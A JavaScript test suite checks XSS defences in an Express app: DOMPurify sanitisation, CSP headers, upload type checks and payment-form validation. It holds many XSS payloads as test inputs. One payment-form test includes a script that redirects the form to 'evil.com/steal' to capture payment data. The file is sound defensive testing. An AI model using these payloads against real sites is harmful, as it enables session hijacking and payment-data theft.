const request = require('supertest');
const express = require('express');
const DOMPurify = require('dompurify');
const { JSDOM } = require('jsdom');

// Setup DOMPurify for server-side testing
const window = new JSDOM('').window;
const purify = DOMPurify(window);

// Import XSS prevention utilities (these would be created based on the design)
const { sanitizeHTML, createSafeElement } = require('../../utils/domSanitizer');
const { safeSetContent, safeAppendHTML } = require('../../utils/safeDOMUtils');

describe('XSS Security Tests', () => {
  describe('HTML Sanitization', () => {
    test('should remove script tags from HTML content', () => {
      const maliciousHTML = '<p>Valid content</p><script>alert("xss")</script>';
      const sanitized = purify.sanitize(maliciousHTML, {
        ALLOWED_TAGS: ['p', 'b', 'i', 'em', 'strong', 'br'],
        ALLOWED_ATTR: []
      });
      
      expect(sanitized).toContain('<p>Valid content</p>');
      expect(sanitized).not.toContain('<script>');
      expect(sanitized).not.toContain('alert("xss")');
    });

    test('should remove dangerous attributes', () => {
      const maliciousHTML = '<p onclick="alert(\'xss\')">Click me</p>';
      const sanitized = purify.sanitize(maliciousHTML, {
        ALLOWED_TAGS: ['p'],
        ALLOWED_ATTR: []
      });
      
      expect(sanitized).toContain('<p>Click me</p>');
      expect(sanitized).not.toContain('onclick');
      expect(sanitized).not.toContain('alert');
    });

    test('should remove javascript: URLs', () => {
      const maliciousHTML = '<a href="javascript:alert(\'xss\')">Link</a>';
      const sanitized = purify.sanitize(maliciousHTML, {
        ALLOWED_TAGS: ['a'],
        ALLOWED_ATTR: ['href']
      });
      
      expect(sanitized).not.toContain('javascript:');
      expect(sanitized).not.toContain('alert');
    });

    test('should preserve safe HTML content', () => {
      const safeHTML = '<p><strong>Important:</strong> This is <em>safe</em> content.</p>';
      const sanitized = purify.sanitize(safeHTML, {
        ALLOWED_TAGS: ['p', 'strong', 'em'],
        ALLOWED_ATTR: []
      });
      
      expect(sanitized).toBe(safeHTML);
    });

    test('should handle nested malicious content', () => {
      const nestedMalicious = '<div><p>Safe</p><script>alert("nested")</script><p>Also safe</p></div>';
      const sanitized = purify.sanitize(nestedMalicious, {
        ALLOWED_TAGS: ['div', 'p'],
        ALLOWED_ATTR: []
      });
      
      expect(sanitized).toContain('<div><p>Safe</p><p>Also safe</p></div>');
      expect(sanitized).not.toContain('<script>');
    });
  });

  describe('DOM Manipulation Security', () => {
    test('should create safe elements without XSS', () => {
      // Mock DOM environment
      const mockDocument = {
        createElement: jest.fn().mockReturnValue({
          textContent: '',
          setAttribute: jest.fn()
        })
      };
      
      global.document = mockDocument;
      
      const element = createSafeElement('div', 'Safe content', { class: 'safe-class' });
      
      expect(mockDocument.createElement).toHaveBeenCalledWith('div');
      expect(element.textContent).toBe('Safe content');
      expect(element.setAttribute).toHaveBeenCalledWith('class', 'safe-class');
    });

    test('should safely set text content', () => {
      const mockElement = {
        textContent: ''
      };
      
      safeSetContent(mockElement, '<script>alert("xss")</script>');
      
      // textContent should contain the raw text, not execute as HTML
      expect(mockElement.textContent).toBe('<script>alert("xss")</script>');
    });

    test('should safely append sanitized HTML', () => {
      const mockParent = {
        appendChild: jest.fn()
      };
      
      const mockDocument = {
        createElement: jest.fn().mockReturnValue({
          innerHTML: '',
          firstChild: null
        })
      };
      
      global.document = mockDocument;
      
      const htmlString = '<p>Safe content</p><script>alert("xss")</script>';
      safeAppendHTML(mockParent, htmlString);
      
      expect(mockDocument.createElement).toHaveBeenCalledWith('div');
    });
  });

  describe('Input Validation and Sanitization', () => {
    let app;
    
    beforeEach(() => {
      app = express();
      app.use(express.json());
      
      // Mock input sanitization middleware
      app.use((req, res, next) => {
        if (req.body) {
          Object.keys(req.body).forEach(key => {
            if (typeof req.body[key] === 'string') {
              req.body[key] = req.body[key].trim();
              // Remove potential script tags
              req.body[key] = req.body[key].replace(/<script\b[^<]*(?:(?!<\/script>)<[^<]*)*<\/script>/gi, '');
            }
          });
        }
        next();
      });
      
      app.post('/test', (req, res) => {
        res.json({ received: req.body });
      });
    });

    test('should sanitize script tags from input', async () => {
      const maliciousInput = {
        name: 'John<script>alert("xss")</script>Doe',
        message: 'Hello <script>document.cookie</script> World'
      };
      
      const response = await request(app)
        .post('/test')
        .send(maliciousInput);
      
      expect(response.body.received.name).toBe('JohnDoe');
      expect(response.body.received.message).toBe('Hello  World');
      expect(response.body.received.name).not.toContain('<script>');
      expect(response.body.received.message).not.toContain('<script>');
    });

    test('should preserve safe content while removing dangerous scripts', async () => {
      const mixedInput = {
        content: 'Safe content <b>bold</b> <script>alert("xss")</script> more safe content'
      };
      
      const response = await request(app)
        .post('/test')
        .send(mixedInput);
      
      expect(response.body.received.content).toContain('Safe content');
      expect(response.body.received.content).toContain('<b>bold</b>');
      expect(response.body.received.content).toContain('more safe content');
      expect(response.body.received.content).not.toContain('<script>');
    });

    test('should handle various XSS attack vectors', async () => {
      const xssVectors = {
        script: '<script>alert("xss")</script>',
        imgOnerror: '<img src="x" onerror="alert(\'xss\')">',
        svgOnload: '<svg onload="alert(\'xss\')">',
        iframeJavascript: '<iframe src="javascript:alert(\'xss\')">',
        linkJavascript: '<a href="javascript:alert(\'xss\')">Click</a>',
        styleExpression: '<div style="expression(alert(\'xss\'))">',
        objectData: '<object data="javascript:alert(\'xss\')">',
        embedSrc: '<embed src="javascript:alert(\'xss\')">'
      };
      
      const response = await request(app)
        .post('/test')
        .send(xssVectors);
      
      // All script tags should be removed
      Object.values(response.body.received).forEach(value => {
        expect(value).not.toContain('<script>');
        expect(value).not.toContain('alert(');
      });
    });
  });

  describe('Content Security Policy (CSP) Compliance', () => {
    let app;
    
    beforeEach(() => {
      app = express();
      
      // Mock CSP headers
      app.use((req, res, next) => {
        res.set({
          'Content-Security-Policy': "default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'",
          'X-Content-Type-Options': 'nosniff',
          'X-Frame-Options': 'DENY',
          'X-XSS-Protection': '1; mode=block'
        });
        next();
      });
      
      app.get('/test', (req, res) => {
        res.send('<html><body>Test page</body></html>');
      });
    });

    test('should include CSP headers in responses', async () => {
      const response = await request(app).get('/test');
      
      expect(response.headers['content-security-policy']).toBeDefined();
      expect(response.headers['content-security-policy']).toContain("default-src 'self'");
      expect(response.headers['x-content-type-options']).toBe('nosniff');
      expect(response.headers['x-frame-options']).toBe('DENY');
      expect(response.headers['x-xss-protection']).toBe('1; mode=block');
    });

    test('should restrict script sources', async () => {
      const response = await request(app).get('/test');
      
      const csp = response.headers['content-security-policy'];
      expect(csp).toContain("script-src 'self'");
      expect(csp).not.toContain("script-src *");
      expect(csp).not.toContain("'unsafe-eval'");
    });
  });

  describe('File Upload Security', () => {
    let app;
    
    beforeEach(() => {
      app = express();
      app.use(express.json());
      
      // Mock secure file upload validation
      const validateFileType = (req, res, next) => {
        const allowedTypes = ['image/jpeg', 'image/png', 'image/jpg', 'application/pdf'];
        const allowedExtensions = ['.jpg', '.jpeg', '.png', '.pdf'];
        
        if (req.body.file) {
          const { mimetype, originalname } = req.body.file;
          const extension = originalname.split('.').pop().toLowerCase();
          
          if (!allowedTypes.includes(mimetype) || !allowedExtensions.includes(`.${extension}`)) {
            return res.status(400).json({ error: 'Invalid file type' });
          }
        }
        next();
      };
      
      app.post('/upload', validateFileType, (req, res) => {
        res.json({ success: true, message: 'File uploaded successfully' });
      });
    });

    test('should accept valid file types', async () => {
      const validFile = {
        file: {
          mimetype: 'image/jpeg',
          originalname: 'photo.jpg'
        }
      };
      
      const response = await request(app)
        .post('/upload')
        .send(validFile);
      
      expect(response.status).toBe(200);
      expect(response.body.success).toBe(true);
    });

    test('should reject malicious file types', async () => {
      const maliciousFiles = [
        { mimetype: 'application/x-php', originalname: 'malicious.php' },
        { mimetype: 'text/html', originalname: 'xss.html' },
        { mimetype: 'application/javascript', originalname: 'script.js' },
        { mimetype: 'application/x-executable', originalname: 'virus.exe' }
      ];
      
      for (const file of maliciousFiles) {
        const response = await request(app)
          .post('/upload')
          .send({ file });
        
        expect(response.status).toBe(400);
        expect(response.body.error).toBe('Invalid file type');
      }
    });

    test('should validate file extensions', async () => {
      const fileWithWrongExtension = {
        file: {
          mimetype: 'image/jpeg',
          originalname: 'image.php' // Wrong extension
        }
      };
      
      const response = await request(app)
        .post('/upload')
        .send(fileWithWrongExtension);
      
      expect(response.status).toBe(400);
      expect(response.body.error).toBe('Invalid file type');
    });
  });

  describe('Payment Form Security', () => {
    test('should sanitize payment form HTML', () => {
      const maliciousPaymentForm = `
        <form action="/payment" method="post">
          <input type="text" name="amount" value="100">
          <script>
            // Steal payment data
            document.forms[0].action = "http://evil.com/steal";
          </script>
          <input type="submit" value="Pay">
        </form>
      `;
      
      const sanitized = purify.sanitize(maliciousPaymentForm, {
        ALLOWED_TAGS: ['form', 'input'],
        ALLOWED_ATTR: ['action', 'method', 'type', 'name', 'value']
      });
      
      expect(sanitized).toContain('<form');
      expect(sanitized).toContain('<input');
      expect(sanitized).not.toContain('<script>');
      expect(sanitized).not.toContain('evil.com');
    });

    test('should validate payment form structure', () => {
      const validPaymentForm = {
        amount: '100.00',
        currency: 'USD',
        merchantId: 'MERCHANT123'
      };
      
      // Mock payment form validation
      const validatePaymentForm = (formData) => {
        const requiredFields = ['amount', 'currency', 'merchantId'];
        const errors = [];
        
        requiredFields.forEach(field => {
          if (!formData[field]) {
            errors.push(`${field} is required`);
          }
        });
        
        if (formData.amount && isNaN(parseFloat(formData.amount))) {
          errors.push('Amount must be a valid number');
        }
        
        return { isValid: errors.length === 0, errors };
      };
      
      const result = validatePaymentForm(validPaymentForm);
      expect(result.isValid).toBe(true);
      expect(result.errors.length).toBe(0);
    });

    test('should reject malformed payment data', () => {
      const malformedPaymentForm = {
        amount: '<script>alert("xss")</script>',
        currency: 'USD<img src=x onerror=alert(1)>',
        merchantId: ''
      };
      
      const validatePaymentForm = (formData) => {
        const errors = [];
        
        // Sanitize and validate amount
        if (formData.amount) {
          const sanitizedAmount = formData.amount.replace(/<[^>]*>/g, '');
          if (isNaN(parseFloat(sanitizedAmount))) {
            errors.push('Invalid amount format');
          }
        }
        
        // Sanitize currency
        if (formData.currency) {
          const sanitizedCurrency = formData.currency.replace(/<[^>]*>/g, '');
          if (!/^[A-Z]{3}$/.test(sanitizedCurrency)) {
            errors.push('Invalid currency format');
          }
        }
        
        if (!formData.merchantId) {
          errors.push('Merchant ID is required');
        }
        
        return { isValid: errors.length === 0, errors };
      };
      
      const result = validatePaymentForm(malformedPaymentForm);
      expect(result.isValid).toBe(false);
      expect(result.errors.length).toBeGreaterThan(0);
    });
  });

  describe('Response Sanitization', () => {
    let app;
    
    beforeEach(() => {
      app = express();
      app.use(express.json());
      
      // Mock response sanitization
      app.use((req, res, next) => {
        const originalJson = res.json;
        res.json = function(data) {
          // Sanitize response data
          const sanitizeObject = (obj) => {
            if (typeof obj === 'string') {
              return purify.sanitize(obj, { ALLOWED_TAGS: [], ALLOWED_ATTR: [] });
            }
            if (Array.isArray(obj)) {
              return obj.map(sanitizeObject);
            }
            if (obj && typeof obj === 'object') {
              const sanitized = {};
              Object.keys(obj).forEach(key => {
                sanitized[key] = sanitizeObject(obj[key]);
              });
              return sanitized;
            }
            return obj;
          };
          
          return originalJson.call(this, sanitizeObject(data));
        };
        next();
      });
      
      app.get('/user/:id', (req, res) => {
        // Mock user data with potential XSS
        const userData = {
          id: req.params.id,
          name: 'John<script>alert("xss")</script>Doe',
          bio: 'Hello <img src=x onerror=alert(1)> World',
          comments: [
            'Great service!',
            'Bad experience <script>steal_data()</script>'
          ]
        };
        
        res.json(userData);
      });
    });

    test('should sanitize response data', async () => {
      const response = await request(app).get('/user/123');
      
      expect(response.body.name).toBe('JohnDoe');
      expect(response.body.bio).toBe('Hello  World');
      expect(response.body.comments[1]).toBe('Bad experience ');
      
      // Ensure no script tags in response
      const responseString = JSON.stringify(response.body);
      expect(responseString).not.toContain('<script>');
      expect(responseString).not.toContain('onerror');
      expect(responseString).not.toContain('alert(');
    });
  });

  describe('XSS Prevention Integration', () => {
    test('should prevent stored XSS in database content', () => {
      // Mock database content that might contain XSS
      const dbContent = {
        title: 'Product Review',
        content: 'Great product! <script>alert("stored xss")</script>',
        author: 'User<img src=x onerror=alert(1)>Name'
      };
      
      // Sanitize before displaying
      const sanitized = {
        title: purify.sanitize(dbContent.title),
        content: purify.sanitize(dbContent.content, {
          ALLOWED_TAGS: ['b', 'i', 'em', 'strong', 'p'],
          ALLOWED_ATTR: []
        }),
        author: purify.sanitize(dbContent.author)
      };
      
      expect(sanitized.content).toContain('Great product!');
      expect(sanitized.content).not.toContain('<script>');
      expect(sanitized.author).toBe('UserName');
    });

    test('should prevent reflected XSS in URL parameters', () => {
      const maliciousParam = '<script>alert("reflected xss")</script>';
      const sanitizedParam = purify.sanitize(maliciousParam);
      
      expect(sanitizedParam).not.toContain('<script>');
      expect(sanitizedParam).not.toContain('alert(');
    });

    test('should handle DOM-based XSS prevention', () => {
      // Mock DOM manipulation that could be vulnerable
      const userInput = 'Hello<img src=x onerror=alert(1)>World';
      
      // Safe DOM manipulation
      const mockElement = { textContent: '' };
      mockElement.textContent = userInput; // This is safe
      
      expect(mockElement.textContent).toBe('Hello<img src=x onerror=alert(1)>World');
      // The content is treated as text, not HTML, so it's safe
    });
  });
});